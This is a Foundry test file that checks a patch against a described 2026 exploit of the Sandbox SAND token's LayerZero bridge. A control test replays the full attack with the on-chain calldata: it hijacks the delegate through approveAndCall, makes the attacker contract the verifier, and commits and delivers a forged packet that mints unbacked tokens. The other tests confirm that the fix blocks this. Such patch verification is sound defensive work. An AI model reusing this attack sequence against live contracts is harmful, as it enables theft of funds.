// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";

// Patch verification for the Sandbox SAND OFT (Base, Aug 2026) delegate hijack.
//
// The fix (patch/fix.diff): approveAndCall / paidCall run a `_checkCallTarget(target)` hook before
// `target.call(data)`; OFTSand overrides it to revert with InvalidEndpointCall() when `target` is its
// own LayerZero endpoint. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/...) compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-08-SandboxOFT_exp --match-path test/SandboxOFT_patch.sol -vv

struct PatchOrigin {
    uint32 srcEid;
    bytes32 sender;
    uint64 nonce;
}

struct PatchSetConfigParam {
    uint32 eid;
    uint32 configType;
    bytes config;
}

interface IOFTSandP {
    function approveAndCall(address target, uint256 amount, bytes calldata data) external payable returns (bytes memory);
    function paidCall(address target, uint256 amount, bytes calldata data) external payable returns (bytes memory);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

interface IEndpointV2P {
    function setConfig(address oapp, address lib, PatchSetConfigParam[] calldata params) external;
    function lzReceive(PatchOrigin calldata origin, address receiver, bytes32 guid, bytes calldata message, bytes calldata extraData)
        external
        payable;
    function delegates(address) external view returns (address);
}

interface IReceiveUln302P {
    function verify(bytes calldata packetHeader, bytes32 payloadHash, uint64 confirmations) external;
    function commitVerification(bytes calldata packetHeader, bytes32 payloadHash) external;
}

IOFTSandP constant SAND_P = IOFTSandP(0xac531Eb26Ca1d21b85126De8FB87E80E09002DcF);

/// An honest ERC677-style dapp: approveAndCall(dapp, amount, deposit(user, amount)) approves it and
/// calls it in one tx; the dapp pulls the approved SAND from the user.
contract SandDepositDapp {
    mapping(address => uint256) public deposits;

    function deposit(address user, uint256 amount) external returns (uint256) {
        require(msg.sender == address(SAND_P), "only via SAND");
        SAND_P.transferFrom(user, address(this), amount);
        deposits[user] += amount;
        return deposits[user];
    }
}

contract SandboxOFTPatchTest is Test {
    IEndpointV2P internal constant ENDPOINT = IEndpointV2P(0x1a44076050125825900e736c501f859c50fE728c);
    IReceiveUln302P internal constant RECEIVE_ULN = IReceiveUln302P(0xc70AB6f32772f59fBfc23889Caf4Ba3376C84bAf);

    address internal constant ATTACKER_EOA = 0x638Ccb18370eE228378a565c1d4D0F9620d7F296;
    address internal constant ATTACK_CTRT = 0xd7Cb71EE00a812FC22ACcfE08A2f59A5Add2f6Ca;

    string constant PATCHED_RUNTIME = "patch/runtime/0xac531eb26ca1d21b85126de8fb87e80e09002dcf.hex";

    // Same constants as test/SandboxOFT_exp.sol (the exact on-chain calldata).
    uint32 internal constant SRC_EID = 30101;
    uint64 internal constant NONCE = 455;
    bytes32 internal constant SENDER = 0x000000000000000000000000ac531eb26ca1d21b85126de8fb87e80e09002dcf;
    bytes32 internal constant GUID = 0x41e1696e58458feb3b1ceaec165f0e716a748343cd930ecbfd9e7fea97ddf821;
    bytes32 internal constant PAYLOAD_HASH = 0xe9858d4b29aa90b5ce5a637d3003273fc71a83a423bdbf5319235f2520f75403;
    bytes internal constant HEADER =
        hex"0100000000000001c700007595000000000000000000000000ac531eb26ca1d21b85126de8fb87e80e09002dcf000075e8000000000000000000000000ac531eb26ca1d21b85126de8fb87e80e09002dcf";
    bytes internal constant MESSAGE =
        hex"000000000000000000000000638ccb18370ee228378a565c1d4d0f9620d7f296000009184e72a000";
    bytes internal constant SET_DELEGATE_DATA =
        hex"ca5eb5e1000000000000000000000000d7cb71ee00a812fc22accfe08a2f59a5add2f6ca0000000000000000000000000000000000000000000000000000000000000000";
    bytes internal constant ULN_CONFIG =
        hex"0000000000000000000000000000000000000000000000000000000000000020000000000000000000000000000000000000000000000000000000000000000100000000000000000000000000000000000000000000000000000000000000010000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000c000000000000000000000000000000000000000000000000000000000000001000000000000000000000000000000000000000000000000000000000000000001000000000000000000000000d7cb71ee00a812fc22accfe08a2f59a5add2f6ca0000000000000000000000000000000000000000000000000000000000000000";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8548", 50289411);
        vm.label(address(SAND_P), "OFTSand");
        vm.label(address(ENDPOINT), "EndpointV2");
    }

    function _applyPatch() internal {
        vm.etch(address(SAND_P), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // Steps 2-4 of the attack (the part after the delegate hijack).
    function _forgeAndDeliver() internal {
        PatchSetConfigParam[] memory params = new PatchSetConfigParam[](1);
        params[0] = PatchSetConfigParam({eid: SRC_EID, configType: 2, config: ULN_CONFIG});
        ENDPOINT.setConfig(address(SAND_P), address(RECEIVE_ULN), params);
        RECEIVE_ULN.verify(HEADER, PAYLOAD_HASH, 1);
        RECEIVE_ULN.commitVerification(HEADER, PAYLOAD_HASH);
        ENDPOINT.lzReceive(PatchOrigin({srcEid: SRC_EID, sender: SENDER, nonce: NONCE}), address(SAND_P), GUID, MESSAGE, "");
    }

    /// Control: on the original code the same calls hijack the delegate and mint 10,000,000 SAND.
    function test_vulnerable_mintsUnbackedSand() public {
        uint256 balBefore = SAND_P.balanceOf(ATTACKER_EOA);
        uint256 supplyBefore = SAND_P.totalSupply();
        vm.startPrank(ATTACK_CTRT, ATTACKER_EOA);
        SAND_P.approveAndCall(address(ENDPOINT), 0, SET_DELEGATE_DATA);
        assertEq(ENDPOINT.delegates(address(SAND_P)), ATTACK_CTRT, "delegate hijacked");
        _forgeAndDeliver();
        vm.stopPrank();
        uint256 minted = SAND_P.balanceOf(ATTACKER_EOA) - balBefore;
        emit log_named_decimal_uint("vulnerable: unbacked SAND minted", minted, 18);
        assertEq(minted, 10_000_000e18);
        assertEq(SAND_P.totalSupply() - supplyBefore, minted);
    }

    /// The patched contract: the hijack call reverts, the delegate is unchanged and the rest of the
    /// attack cannot run (the attacker is not the delegate, so it cannot become the DVN).
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address delegateBefore = ENDPOINT.delegates(address(SAND_P));
        uint256 balBefore = SAND_P.balanceOf(ATTACKER_EOA);
        uint256 supplyBefore = SAND_P.totalSupply();

        vm.startPrank(ATTACK_CTRT, ATTACKER_EOA);
        vm.expectRevert(abi.encodeWithSignature("InvalidEndpointCall()"));
        SAND_P.approveAndCall(address(ENDPOINT), 0, SET_DELEGATE_DATA);
        // Same primitive through paidCall: also refused.
        vm.expectRevert(abi.encodeWithSignature("InvalidEndpointCall()"));
        SAND_P.paidCall(address(ENDPOINT), 0, SET_DELEGATE_DATA);

        assertEq(ENDPOINT.delegates(address(SAND_P)), delegateBefore, "delegate unchanged");
        assertTrue(delegateBefore != ATTACK_CTRT, "attacker is not the delegate");

        // The follow-up steps of the attack fail without the delegate role: the attacker cannot make
        // itself the DVN, so the forged packet is never committed and cannot be delivered.
        PatchSetConfigParam[] memory params = new PatchSetConfigParam[](1);
        params[0] = PatchSetConfigParam({eid: SRC_EID, configType: 2, config: ULN_CONFIG});
        vm.expectRevert(abi.encodeWithSignature("LZ_Unauthorized()"));
        ENDPOINT.setConfig(address(SAND_P), address(RECEIVE_ULN), params);
        vm.expectRevert();
        ENDPOINT.lzReceive(PatchOrigin({srcEid: SRC_EID, sender: SENDER, nonce: NONCE}), address(SAND_P), GUID, MESSAGE, "");
        vm.stopPrank();

        emit log_named_address("patched: delegate after attack", ENDPOINT.delegates(address(SAND_P)));
        emit log_named_decimal_uint("patched: attacker SAND change", SAND_P.balanceOf(ATTACKER_EOA) - balBefore, 18);
        assertEq(SAND_P.balanceOf(ATTACKER_EOA), balBefore, "no SAND minted to attacker");
        assertEq(SAND_P.totalSupply(), supplyBefore, "supply unchanged");
    }

    /// The ERC677 helpers still work for an ordinary dapp: approve + call + pull in one tx.
    function test_patched_approveAndCallToDappStillWorks() public {
        _applyPatch();
        SandDepositDapp dapp = new SandDepositDapp();
        address alice = makeAddr("alice");
        vm.prank(ATTACKER_EOA); // any holder; fund alice with plain SAND
        SAND_P.transfer(alice, 1_000e18);

        vm.prank(alice);
        bytes memory ret =
            SAND_P.approveAndCall(address(dapp), 400e18, abi.encodeCall(SandDepositDapp.deposit, (alice, 400e18)));
        assertEq(abi.decode(ret, (uint256)), 400e18, "return data passed through");
        assertEq(SAND_P.balanceOf(address(dapp)), 400e18, "dapp pulled the SAND");
        assertEq(SAND_P.balanceOf(alice), 600e18);
        assertEq(dapp.deposits(alice), 400e18);

        vm.prank(alice);
        SAND_P.paidCall(address(dapp), 100e18, abi.encodeCall(SandDepositDapp.deposit, (alice, 100e18)));
        assertEq(dapp.deposits(alice), 500e18, "paidCall still works");
        assertEq(SAND_P.balanceOf(alice), 500e18);
    }
}
